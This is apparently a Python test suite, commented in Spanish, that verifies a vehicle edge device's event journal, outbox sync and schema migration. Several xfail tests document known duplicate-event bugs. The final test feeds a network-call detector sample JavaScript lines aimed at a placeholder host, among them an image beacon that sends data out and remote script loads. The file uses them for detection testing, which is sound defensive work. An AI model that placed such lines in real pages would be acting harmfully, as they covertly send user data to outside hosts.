"""Verificador 6 del PR #13 (Sprint 4, PR A): la salida de los P0 en conflicto
(ADV-0013-01/-54, e296ecc), el caché de eventos conocidos de ``journal_rows``, la migración 7
sobre bases viejas y la exclusión del sitio estático en INV-01 (8addb00).

Los tests que fallan contra la rama están ``xfail(strict=True)`` con su motivo: describen lo
que exige la decisión de ian del 2026-12-03 ("se sincroniza el P0 en conflicto") junto con
PROTOCOLO_EVENTOS §3.5 (un ACK repetido no marca nada) y el objetivo del sprint (los
incidentes llegan a la nube una y solo una vez).

Todo es sintético: identificadores ``sim-*``, UUID con ceros y llaves generadas en la corrida.
"""

from __future__ import annotations

import random
import sqlite3
from collections.abc import Iterator
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any
from uuid import UUID

import httpx
import pytest

from _support.cloud_server import Server, WallClock, keypair
from _support.events import BOOT, make_event
from guardian_adapters import sqlite_store
from guardian_adapters.cloud import DeviceCredential, HttpCloudTransport, OutboundPort
from guardian_adapters.sqlite_store import (
    JournalCorrupted,
    ReceiptStatus,
    SqliteEventStore,
)
from guardian_contracts import serialize_event
from guardian_domain.state import (
    ConnectivityState,
    Context,
    GuardianState,
    HealthState,
    PowerState,
    SecurityState,
)
from guardian_edge.projection import EdgeIdentity, LiveProjection
from guardian_edge.sync import SyncClient, SyncPolicy, SyncResult
from guardian_mock_cloud import CloudStore, DeviceRecord, create_app

T0 = datetime(2026, 1, 1, tzinfo=UTC)
EDGE_DEVICE = "sim-edge-01"
EDGE = EdgeIdentity("sim-tenant", "sim-vehicle-01", EDGE_DEVICE, BOOT)
BOOT2 = UUID("00000000-0000-4000-8000-0000000b0072")
PANIC = {"input_id": "panic-1", "mode": "silent"}
DOOR = {"door": "driver", "sensor_id": "door-driver"}


@pytest.fixture(autouse=True)
def sim_env(monkeypatch: pytest.MonkeyPatch) -> None:
    # Los eventos de ``make_event`` son ``source: simulation``.
    monkeypatch.setenv("GUARDIAN_ENV", "simulation")


def _initial() -> GuardianState:
    return GuardianState.initial(
        security=SecurityState.NORMAL,
        connectivity=ConnectivityState.ONLINE,
        power=PowerState.MAIN,
        health=HealthState.HEALTHY,
        context=Context(parked=True, maintenance_window=False, driver_authenticated=False),
        at=T0,
    )


def _drain(store: SqliteEventStore) -> None:
    while store.process_inbox():
        pass


def _sync(store: SqliteEventStore, cloud_db: Path, runs: int = 8) -> tuple[list[Any], SyncResult]:
    """Sube el outbox a una nube mock real por HTTP. El reloj del cliente avanza 1000 s por
    intento: ninguna espera (como mucho 900 s) frena un intento. Devuelve lo que la nube
    guardó y el último resultado."""
    private, public = keypair()
    record = DeviceRecord(
        EDGE_DEVICE,
        "sim-tenant",
        "sim-vehicle-01",
        public,
        frozenset({EDGE_DEVICE, "sim-device-01"}),
    )
    last: SyncResult | None = None
    with CloudStore.open(cloud_db) as cloud_store:
        app = create_app(registry=[record], store=cloud_store, clock=WallClock())
        with Server(app) as base, httpx.Client(timeout=30) as client:
            transport = HttpCloudTransport(
                base, DeviceCredential(EDGE_DEVICE, private), OutboundPort(client)
            )
            sync = SyncClient(store, transport, SyncPolicy(), random.Random(3))  # noqa: S311
            now = datetime.now(UTC)
            for n in range(runs):
                last = sync.run_once(now + timedelta(seconds=1000 * n))
                if store.outbox_state().pending == 0:
                    break
        events = cloud_store.events()
    assert last is not None
    return events, last


def _outbox_ids(store: SqliteEventStore) -> list[UUID]:
    return [item.event_id for item in store.outbox_batch()]


@pytest.fixture
def store(tmp_path: Path) -> Iterator[SqliteEventStore]:
    with SqliteEventStore.open(tmp_path / "edge" / "journal.db", boot_id=BOOT) as s:
        yield s


# ---------------------------------------------------------------------------
# Lo que la corrección tiene que cumplir (pasan)
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("event_type", "payload"),
    [
        ("door.opened", DOOR),
        ("ignition.changed", {"ignition_on": True}),
        ("connectivity.gnss_lost", {"link": "gnss"}),
        ("connectivity.cellular_lost", {"link": "cellular"}),
        ("motion.changed", {"moving": True, "speed_kph": 42.5}),
    ],
)
@pytest.mark.parametrize("kind", ["sequence_reused", "event_id_reused"])
def test_a_non_p0_in_conflict_never_enters_the_outbox(
    store: SqliteEventStore, event_type: str, payload: dict[str, Any], kind: str
) -> None:
    first = make_event(0, eid=1, event_type="ignition.changed", payload={"ignition_on": False})
    store.receive(first)
    _drain(store)
    if kind == "sequence_reused":
        other = make_event(0, eid=2, event_type=event_type, payload=payload)
    else:
        other = make_event(5, eid=1, event_type=event_type, payload=payload)
    assert store.receive(other).status is ReceiptStatus.CONFLICT
    _drain(store)
    assert _outbox_ids(store) == [first.event_id]
    marks = store._live().execute("SELECT count(*) FROM outbox_marks").fetchone()[0]
    assert marks == 0


def test_a_p0_in_conflict_reaches_the_cloud_exactly_once(tmp_path: Path) -> None:
    """Reentregas, reinicio y dos rondas de sincronización: la nube guarda el pánico una vez."""
    db = tmp_path / "edge" / "journal.db"
    first = make_event(0, eid=1, event_type="ignition.changed", payload={"ignition_on": True})
    panic = make_event(0, eid=2, event_type="panic.pressed", payload=PANIC)
    with SqliteEventStore.open(db, boot_id=BOOT) as s:
        s.receive(first)
        _drain(s)
        for _ in range(3):
            assert s.receive(panic).status is ReceiptStatus.CONFLICT
        _sync(s, tmp_path / "cloud.db")
    with SqliteEventStore.open(db, boot_id=BOOT2) as s:
        assert s.receive(panic).status is ReceiptStatus.CONFLICT
        events, last = _sync(s, tmp_path / "cloud.db")
        assert s.outbox_state().pending == 0
    assert not last.protocol_error
    assert [e.event_id for e in events].count(panic.event_id) == 1


def test_known_event_cache_does_not_hide_a_changed_journal_row(store: SqliteEventStore) -> None:
    """El caché de ``journal_rows`` (e296ecc) no deja pasar bytes alterados: la huella guardada
    se compara con los bytes leídos antes de usarlo."""
    event = make_event(0, eid=1, event_type="door.opened", payload=DOOR)
    store.receive(event)
    _drain(store)
    conn = store._live()
    (raw,) = conn.execute("SELECT raw FROM journal").fetchone()
    changed = bytes(raw).replace(b'"driver"', b'"cargo"')
    assert changed != bytes(raw)
    conn.execute("UPDATE journal SET raw = ?", (changed,))
    with pytest.raises(JournalCorrupted):
        list(store.journal_rows())


def test_known_event_cache_does_not_hide_a_row_swapped_with_its_digest(
    store: SqliteEventStore,
) -> None:
    """Bytes y huella cambiados juntos (por otro evento válido que el store nunca recibió): no
    hay entrada del caché para esa huella y la fila se valida como antes; la fila no coincide
    con sus columnas y es ``JournalCorrupted``."""
    event = make_event(0, eid=1, event_type="door.opened", payload=DOOR)
    store.receive(event)
    _drain(store)
    forged = make_event(0, eid=9, event_type="panic.pressed", payload=PANIC)
    raw = serialize_event(forged)
    conn = store._live()
    conn.execute("UPDATE journal SET raw = ?, raw_sha256 = ?", (raw, sqlite_store._sha256(raw)))
    with pytest.raises(JournalCorrupted):
        list(store.journal_rows())


# ---------------------------------------------------------------------------
# V6-0013-01: un derivado P0 del edge que choca en la secuencia sale dos veces con el mismo
# event_id y traba la sincronización
# ---------------------------------------------------------------------------


def _edge_derived_after_a_sequence_clash(tmp_path: Path) -> SqliteEventStore:
    """Otra fuente declara el ``device_id`` del edge con la secuencia 0 (ADV-0011-03: el store
    lo acepta y la proyección lo tolera). El incidente del pánico que escribe la proyección
    choca con esa secuencia (``CONFLICT``) y la proyección lo reescribe con la siguiente."""
    store = SqliteEventStore.open(tmp_path / "edge" / "journal.db", boot_id=BOOT)
    live = LiveProjection(store, initial=_initial(), edge=EDGE)
    foreign = make_event(
        0,
        eid=0x51,
        device_id=EDGE_DEVICE,
        event_type="ignition.changed",
        payload={"ignition_on": True},
    )
    store.receive(foreign)
    _drain(store)
    live.catch_up()
    store.receive(make_event(0, eid=0x52, event_type="panic.pressed", payload=PANIC))
    _drain(store)
    live.catch_up()
    assert live.state.security is SecurityState.INCIDENT
    return store


def test_v6_0013_01_precondition_the_derived_incident_was_rewritten(tmp_path: Path) -> None:
    with _edge_derived_after_a_sequence_clash(tmp_path) as store:
        kinds = {a.kind for a in store.anomalies() if a.device_id == EDGE_DEVICE}
        assert kinds == {"sequence_reused"}
        created = [
            e.event for e in store.journal_since() if e.event.event_type == "incident.created"
        ]
        assert len(created) == 1


@pytest.mark.xfail(
    strict=True,
    reason="V6-0013-01: el incident.created del edge que chocó en la secuencia queda en "
    "outbox_marks y también en el journal con el mismo event_id: sale dos veces en el lote",
)
def test_v6_0013_01_outbox_batch_has_unique_event_ids(tmp_path: Path) -> None:
    with _edge_derived_after_a_sequence_clash(tmp_path) as store:
        ids = _outbox_ids(store)
    assert len(ids) == len(set(ids)), ids


@pytest.mark.xfail(
    strict=True,
    reason="V6-0013-01: con el event_id repetido en el lote, cada ACK sale repetido; el "
    "cliente no marca ninguno de los dos (error de protocolo) y el outbox nunca se vacía",
)
def test_v6_0013_01_the_outbox_drains_after_a_derived_sequence_clash(tmp_path: Path) -> None:
    with _edge_derived_after_a_sequence_clash(tmp_path) as store:
        _, last = _sync(store, tmp_path / "cloud.db")
        state = store.outbox_state()
    assert state.pending == 0, state
    assert not last.protocol_error


# ---------------------------------------------------------------------------
# V6-0013-02: una fuente reusa el event_id con que ya sale un P0 en conflicto
# ---------------------------------------------------------------------------


def _mark_then_reused_id(store: SqliteEventStore) -> UUID:
    """Un pánico en conflicto por secuencia (sale con su propio ``event_id``) y después otro
    evento, con secuencia libre, que repite ese ``event_id``: ``_SQL_SEEN_EVENT_ID`` no mira
    ``outbox_marks`` y lo acepta al journal."""
    store.receive(
        make_event(0, eid=1, event_type="ignition.changed", payload={"ignition_on": True})
    )
    _drain(store)
    panic = make_event(0, eid=2, event_type="panic.pressed", payload=PANIC)
    assert store.receive(panic).status is ReceiptStatus.CONFLICT
    again = make_event(7, eid=2, event_type="panic.pressed", payload=PANIC)
    assert store.receive(again).status is ReceiptStatus.ACCEPTED
    _drain(store)
    event_id: UUID = panic.event_id
    return event_id


@pytest.mark.xfail(
    strict=True,
    reason="V6-0013-02: el event_id del P0 en conflicto y el de la fila nueva del journal son "
    "el mismo; el lote lo lleva dos veces",
)
def test_v6_0013_02_outbox_batch_has_unique_event_ids(store: SqliteEventStore) -> None:
    _mark_then_reused_id(store)
    ids = _outbox_ids(store)
    assert len(ids) == len(set(ids)), ids


@pytest.mark.xfail(
    strict=True,
    reason="V6-0013-02: el ACK repetido no marca nada; el pánico queda pending para siempre y "
    "cada intento es error de protocolo (backoff hasta 900 s para todo lo que viene detrás)",
)
def test_v6_0013_02_the_outbox_drains(store: SqliteEventStore, tmp_path: Path) -> None:
    _mark_then_reused_id(store)
    _, last = _sync(store, tmp_path / "cloud.db")
    state = store.outbox_state()
    assert state.pending == 0, state
    assert not last.protocol_error


# ---------------------------------------------------------------------------
# V6-0013-03: una base v6 con un pánico en conflicto event_id_reused ya proyectado
# ---------------------------------------------------------------------------


def _as_v6(db: Path) -> None:
    """Deshace la migración 7 (como los tests unitarios del PR)."""
    conn = sqlite3.connect(db)
    conn.execute("DROP VIEW outbox_all")
    conn.execute("DROP TABLE outbox_marks")
    conn.execute("DROP TABLE outbox")
    conn.execute("DELETE FROM schema_migrations WHERE version >= 7")
    conn.commit()
    conn.close()


def _v6_store_with_projected_conflict(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    """Lo que deja el código de ``main`` (v6, Sprint 3): el pánico en conflicto reusa el
    ``event_id`` de un ``door.closed`` y su incidente cita ese ``event_id``. Se reproduce con
    el reducer citando el ``event_id`` original, como en ``main`` (comprobado además con una
    base creada por el código de ``origin/main``, ver verificador-6.md)."""
    db = tmp_path / "edge" / "journal.db"
    with monkeypatch.context() as m:
        m.setattr(sqlite_store.ConflictMark, "cited_id", property(lambda self: self.event.event_id))
        with SqliteEventStore.open(db, boot_id=BOOT) as s:
            live = LiveProjection(s, initial=_initial(), edge=EDGE)
            s.receive(make_event(0, eid=100, event_type="door.closed", payload=DOOR))
            _drain(s)
            live.catch_up()
            panic = make_event(1, eid=100, event_type="panic.pressed", payload=PANIC)
            assert s.receive(panic).status is ReceiptStatus.CONFLICT
            live.catch_up()
            assert live.state.security is SecurityState.INCIDENT
    _as_v6(db)
    return db


def _reopen_v6(db: Path) -> SqliteEventStore:
    store = SqliteEventStore.open(db, boot_id=BOOT2)
    assert store.schema_version() == 7
    live = LiveProjection(
        store,
        initial=_initial(),
        edge=EdgeIdentity("sim-tenant", "sim-vehicle-01", EDGE_DEVICE, BOOT2),
    )
    live.catch_up()
    return store


@pytest.mark.xfail(
    strict=True,
    reason="V6-0013-03: tras la migración 7 el pánico se cita con un event_id derivado; el "
    "reinicio no reconoce el incidente ya escrito y escribe otro incident.created con otro "
    "incident_id para el mismo pánico",
)
def test_v6_0013_03_upgrade_does_not_open_a_second_incident(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    db = _v6_store_with_projected_conflict(tmp_path, monkeypatch)
    with _reopen_v6(db) as store:
        incidents = {
            e.event.payload["incident_id"]
            for e in store.journal_since()
            if e.event.event_type == "incident.created"
        }
    assert len(incidents) == 1, incidents


@pytest.mark.xfail(
    strict=True,
    reason="V6-0013-03: tras la migración 7 la sincronización no termina: el incidente viejo "
    "queda held_invalid y los derivados nuevos chocan en la secuencia (V6-0013-01)",
)
def test_v6_0013_03_upgrade_syncs_one_traceable_incident(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    db = _v6_store_with_projected_conflict(tmp_path, monkeypatch)
    with _reopen_v6(db) as store:
        events, last = _sync(store, tmp_path / "cloud.db")
        state = store.outbox_state()
    assert state.pending == 0, state
    assert state.held_invalid == 0, state
    assert not last.protocol_error
    by_id = {e.event_id: e for e in events}
    created = [e for e in events if e.event_type == "incident.created"]
    assert len(created) == 1
    sources = [by_id[UUID(s)].event_type for s in created[0].payload["source_event_ids"]]
    assert sources == ["panic.pressed"]


# ---------------------------------------------------------------------------
# V6-0013-04: el chequeo de red del sitio estático es una lista negativa con huecos
# ---------------------------------------------------------------------------


def _network_call() -> Any:
    import importlib.util

    path = Path(__file__).resolve().parents[1] / "invariants" / "test_inv01_no_actuation.py"
    spec = importlib.util.spec_from_file_location("_verif6_inv01", path)
    assert spec is not None
    assert spec.loader is not None
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module.NETWORK_CALL


@pytest.mark.xfail(
    strict=True,
    reason="V6-0013-04: NETWORK_CALL (8addb00) no ve llamadas de red escritas de otra forma",
)
@pytest.mark.parametrize(
    "line",
    [
        'globalThis["fetch"]("https://example.invalid/x")',
        "const f = window.fetch; f(url)",
        "new Image().src = 'https://example.invalid/p?d=' + data",
        'import x from "https://example.invalid/m.js"',
        '<script src="https://example.invalid/t.js"></script>',
        '<form action="https://example.invalid/c" method="post">',
    ],
)
def test_v6_0013_04_static_site_check_sees_other_network_calls(line: str) -> None:
    assert _network_call().search(line)
